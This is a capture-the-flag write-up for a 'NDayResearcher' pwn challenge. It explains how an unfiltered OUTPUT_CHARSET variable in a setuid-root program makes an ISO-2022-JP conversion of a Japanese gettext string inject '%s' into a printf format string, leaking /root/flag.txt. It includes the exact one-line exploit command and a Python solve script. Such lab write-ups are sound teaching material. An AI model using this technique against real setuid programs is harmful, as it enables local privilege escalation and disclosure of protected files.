# NDayResearcher — Pwn (docker)

- **ID:** 75
- **Category:** pwn
- **Author:** t4k1
- **Type:** docker (instance started through the API)
- **Description:**
  > The patch is out. The advisory is public. The PoC isn't.  
  > Are you ready for your first n-day bug?
- **Provided files:** `dist.zip` (`labtoken.c`, binary `labtoken`)

The challenge puts us in the shoes of a researcher who has to turn a security advisory into an exploit. We have a setuid-root binary, `labtoken`, and a lab machine on which we need to read `/root/flag.txt`. No PoC is given: we have to understand the flaw described in the advisory and trigger it from the source code and the binary.

## A Docker instance and a shell over TLS

The instance is started through the platform API:

```bash
python3 ctfd_client.py POST /api/v1/container '{"challenge_id":75}'
python3 ctfd_client.py GET '/api/v1/docker_status?challenge_id=75'
```

The response gives a host and port `443` with `conn_type: tcp`. We connect over TLS, passing the hostname as SNI:

```bash
openssl s_client -connect 4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club:443 \
  -quiet -servername 4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club
```

We land directly in a Bash shell as user `researcher`, uid 1001:

```text
  n-day research lab  //  box: lab-07
  ------------------------------------------------------------
  A glibc advisory landed this morning (~/ADVISORY.txt).
  No public PoC yet. Prove this box is exploitable: read /root/flag.txt.
  ------------------------------------------------------------
researcher@challenge:~$ id
uid=1001(researcher) gid=1001(researcher) groups=1001(researcher)
```

## The CVE-2026-136270 advisory

The first thing to do is read the file mentioned in the banner:

```bash
cat ~/ADVISORY.txt
```

The advisory, fictional within the challenge scenario, describes CVE-2026-136270:

- affected product: GNU C Library (glibc), versions 2.2 through 2.44;
- impact: local privilege escalation;
- cause: in secure-execution mode (`AT_SECURE`, i.e. for a setuid/setgid program), glibc strips environment variables that could influence the privileged process, **but forgets `OUTPUT_CHARSET`**;
- consequence: a local user can set `OUTPUT_CHARSET` for a setuid program; glibc honours it and converts translated gettext messages to that character set before handing them back to the program;
- programs that pass those translated messages directly as a format string to `printf` can then behave unexpectedly.

On the box, the libc is indeed an Ubuntu glibc 2.39:

```text
ldd (Ubuntu GLIBC 2.39-0ubuntu8.9) 2.39
```

## labtoken, setuid root and gettext

The binary from `dist.zip` matches `/usr/local/bin/labtoken`, owned by root with the setuid bit:

```text
-rwsr-xr-x 1 root root 16728 /usr/local/bin/labtoken
```

Its source, `labtoken.c`, shows the mechanism:

```c
#define _(s) gettext(s)
#define TOKEN_FILE "/root/flag.txt"

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setlocale(LC_ALL, "");
  bindtextdomain("labtoken", "/usr/share/locale");
  textdomain("labtoken");
  ...
  if (!strcmp(argv[1], "status")) {
    char token[128] = {0};
    FILE *f = fopen(TOKEN_FILE, "r");
    if (!f) { perror("cannot read the lab token"); return 1; }
    if (!fgets(token, sizeof token, f)) token[0] = 0;
    fclose(f);
    token[strcspn(token, "\n")] = 0;

    // only ever show the first 8 characters
    printf(_("Lab token: %.8s******** (redacted)\n"), token);
    return 0;
  }
  ...
}
```

So `labtoken status` opens `/root/flag.txt` with root privileges, but is only supposed to show its first eight characters:

```text
researcher@challenge:~$ labtoken status
Lab token: shellmat******** (redacted)
```

The crucial detail is that the format string passed to `printf` is not a constant: it is the result of `gettext(...)` / `dcgettext(...)`, hence a translation loaded from `/usr/share/locale`. And gettext converts that translation to the character set named by `OUTPUT_CHARSET`. That is exactly the combination described in the advisory: an environment variable that should be filtered in setuid mode is not, and it influences a string that ends up as a `printf` format string.

## The Japanese catalogue

We list the catalogues installed for this domain:

```text
/usr/share/locale/fr/LC_MESSAGES/labtoken.mo
/usr/share/locale/de/LC_MESSAGES/labtoken.mo
/usr/share/locale/ja/LC_MESSAGES/labtoken.mo
```

Then the available locales:

```text
$ locale -a
C
C.utf8
POSIX
ja_JP.UTF-8
```

Apart from C/POSIX, only `ja_JP.UTF-8` is installed. Forcing that locale gives us the Japanese translation:

```text
$ LC_ALL=ja_JP.UTF-8 labtoken status
トークン: shellmat********（伏せ字）
```

So the translated string for the status message is:

```text
トークン: %.8s********（伏せ字）\n
```

We can check the exact contents of the `.mo` file (gettext binary format):

```text
msgid  : Lab token: %.8s******** (redacted)\n
msgstr : トークン: %.8s********（伏せ字）\n
```

The `fr` and `de` catalogues exist, but their locales are not installed; in practice the Japanese one is what matters, because Japanese characters can produce `%` bytes once converted.

## When ISO-2022-JP rewrites the format string

`OUTPUT_CHARSET` asks gettext to convert the UTF-8 translation string to another encoding. Let's try `ISO-2022-JP`:

```text
$ LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
```

Running the translated string through `iconv -f UTF-8 -t ISO-2022-JP` yields these bytes:

```text
1b 24 42 25 48 21 3c 25 2f 25 73 1b 28 42 3a 20 25 2e 38 73 ...
```

Let's break down the first Japanese characters 「トークン」:

| Character | JIS bytes | ASCII interpretation |
|---|---|---|
| ト | `25 48` | `%H` |
| ー | `21 3c` | `!<` |
| ク | `25 2f` | `%/` |
| ン | `25 73` | `%s` |

The sequence `ESC $ B` (`1b 24 42`) switches to JIS mode, then the bytes of 「トークン」 give `%H!<%/`, followed by `%s`. Then `ESC ( B` returns to ASCII for `: %.8s********...`. The format string received by `printf` therefore contains an extra `%s`, injected purely by the choice of encoding.

What `printf` does with that string:

- `%H` and `%/` are not known conversions; glibc copies them literally, and we do find them unchanged in the output.
- The injected `%s` consumes the **first variadic argument** of `printf`, which happens to be `token`, the pointer to the full contents of `/root/flag.txt`. The program then prints the entire secret, without the `%.8s` truncation.
- The `%.8s` intended by the author then looks for a non-existent next argument and prints `(null)`.

## The automated exploit

The final command is a single line:

```bash
LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
```

The raw output contains `ESC` sequences; here they are shown as text for readability, while the script captures the real bytes:

```text
\x1b$B%H!<%/shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}\x1b(B: (null)********\x1b$B!JIz$;;z!K\x1b(B\n
```

The `/` in front of `shellmates` belongs to the `%/` produced by the character ク and is not part of the flag. Also make sure not to include the Japanese parentheses `（伏せ字）` that appear at the end of the line.

The `solve.py` script in `challenges/pwn/ndayresearcher/solve.py` automates everything: it connects to the instance shell over TLS, waits for the prompt, sends the command, captures the raw output (including `ESC` bytes) and extracts the flag with a regex. It takes the host and port as arguments, defaulting to the challenge instance, and disables TLS certificate verification because the instance uses a platform certificate.

```python
#!/usr/bin/env python3
"""
NDayResearcher (pwn, id 75, type docker) — Shellmates BSides Algiers 2k26

La box expose un shell `researcher`. Le binaire /usr/local/bin/labtoken est
setuid root et prend son texte dans les catalogues gettext (fr/de/ja).
Le programme fait :
    printf(_("Lab token: %.8s******** (redacted)\n"), token);
Le paramètre de format vient donc de gettext, qui convertit le message traduit
vers le jeu de caractères désigné par OUTPUT_CHARSET.

Dans les exécutions setuid (AT_SECURE), glibc filtre LANG/LC_* mais — dans
cette version vulnérable — continue d'honorer OUTPUT_CHARSET.
On force la locale japonaise (catalogue ja_JP.UTF-8 installé), puis on demande
une conversion vers ISO-2022-JP. La chaîne traduite « トークン » se retrouve
encodée avec des octets JIS contenant 0x25 0x73 = "%s" :
    %H!<%/%s   (les caractères ト ー ク ン)
Résultat : printf interprète ce "%s" supplémentaire et affiche le premier
argument variadique, c'est-à-dire `token`, le contenu réel de /root/flag.txt
lu par le programme setuid root. Le vrai "%.8s" consomme ensuite une valeur
aberrante et affiche « (null) ».

Exploit :
    LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
"""
import socket, ssl, re, sys, time

# Hôte de l'instance Docker (varie selon l'instance lancée via POST /api/v1/container)
DEFAULT_HOST = "4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club"
DEFAULT_PORT = 443

COMMAND = "LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status\n"

def run(host, port):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((host, port), timeout=10)
    s = ctx.wrap_socket(raw, server_hostname=host)
    s.settimeout(3)

    def recv_until_prompt(timeout=4):
        data = b""
        end = time.time() + timeout
        while time.time() < end:
            try:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
                if b"$ " in data:
                    break
            except socket.timeout:
                break
        return data

    banner = recv_until_prompt()
    # attendre le prompt du shell
    for _ in range(10):
        if b"$ " in banner:
            break
        banner += recv_until_prompt(1)

    s.sendall(COMMAND.encode())
    out = recv_until_prompt(4)
    s.close()
    return out

def main():
    host = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else DEFAULT_PORT
    out = run(host, port)
    print(out.decode(errors="replace"))
    m = re.search(rb"shellmates\{[^}\r\n\x1b]+\}", out)
    if not m:
        print("[!] Flag introuvable dans la sortie", file=sys.stderr)
        sys.exit(1)
    print("FLAG:", m.group().decode())

if __name__ == "__main__":
    main()
```

A run against the instance gives:

```text
$ python3 solve.py
...
FLAG: shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}
```

The regex stops before any `\x1b` byte or newline, which avoids capturing control sequences or the Japanese characters that follow the flag. One trap along the way: `LANG=ja.UTF-8` or `LANGUAGE=fr` do not work, because those locales are not installed or are misnamed; we need `LC_ALL=ja_JP.UTF-8`, which appears in `locale -a`. Likewise, `OUTPUT_CHARSET` acts on the conversion of gettext messages, not on the terminal encoding: the attack works because of the Japanese catalogue translation.

## The flag

```text
shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}
```
